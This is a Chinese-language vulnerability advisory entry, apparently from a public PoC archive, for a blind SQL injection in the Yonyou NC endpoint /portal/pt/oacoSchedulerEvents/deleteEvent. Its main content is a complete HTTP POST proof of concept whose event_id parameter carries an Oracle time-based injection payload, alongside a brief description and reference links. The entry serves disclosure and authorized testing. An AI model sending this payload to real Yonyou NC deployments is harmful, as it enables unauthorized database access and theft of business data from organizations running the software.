---
title: 用友 NC /portal/pt/oacoSchedulerEvents/deleteEvent SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 用友
product: 用友NC
published: '2026-02-25'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/8-f5u-6g6PuVdiHsS2OLoO5JIh-xGC8zsPdwaXzyIK20VSsgjWHVhc0UZwwcGfMbBY51ioAIysTh2b-MKJzrBx0163Kj2COJPr-o1p7PFrwCQoNTGYRxuRS5cQ
references:
- https://www.cnblogs.com/0day-li/p/19007070
- https://mrxn.net/jswz/yonyou-nc-oacoSchedulerEvents-deleteEvent-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-oacoSchedulerEvents%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2842812.html
- https://www.secevery.com/toBugInfo?id=1800764622542905345
- https://cn-sec.com/archives/2844897.html
- https://mrxn.net/jswz/yonyou-nc-oacoSchedulerEvents-agent-sqli.html
- https://www.gm7.org/archives/12638
- https://cn-sec.com/archives/4234411.html
---

# 用友 NC /portal/pt/oacoSchedulerEvents/deleteEvent SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/8-f5u-6g6PuVdiHsS2OLoO5JIh-xGC8zsPdwaXzyIK20VSsgjWHVhc0UZwwcGfMbBY51ioAIysTh2b-MKJzrBx0163Kj2COJPr-o1p7PFrwCQoNTGYRxuRS5cQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **影响产品**：用友NC
- **收录日期**：2026-02-25
- **PoC 状态**：Public

## 描述

用友NC /portal/pt/oacoSchedulerEvents/deleteEvent接口存在 SQL 注入漏洞。该接口未对用户输入的参数进行有效过滤和转义，攻击者可构造恶意 SQL 语句注入到数据库查询中。

## PoC

```http
POST /portal/pt/oacoSchedulerEvents/deleteEvent?pageId=login HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 116
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:127.0) Gecko/20100101 Firefox/127.0
Accept: */*
Accept-Encoding: gzip
Connection: close

event_id=-1'AND 1=dbms_pipe.receive_message('RDS',4)--+#+&startDate=2025-06-27 12:12:12&event_ts=2025-06-27 12:12:12
```

独立文件：[`pocs/2026/2026_用友-nc-portal-pt-oacoschedulerevents-deleteevent-sql-注入漏洞.http`](../../pocs/2026/2026_用友-nc-portal-pt-oacoschedulerevents-deleteevent-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.cnblogs.com/0day-li/p/19007070
- https://mrxn.net/jswz/yonyou-nc-oacoSchedulerEvents-deleteEvent-sqli.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-oacoSchedulerEvents%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2842812.html
- https://www.secevery.com/toBugInfo?id=1800764622542905345
- https://cn-sec.com/archives/2844897.html
- https://mrxn.net/jswz/yonyou-nc-oacoSchedulerEvents-agent-sqli.html
- https://www.gm7.org/archives/12638
- https://cn-sec.com/archives/4234411.html
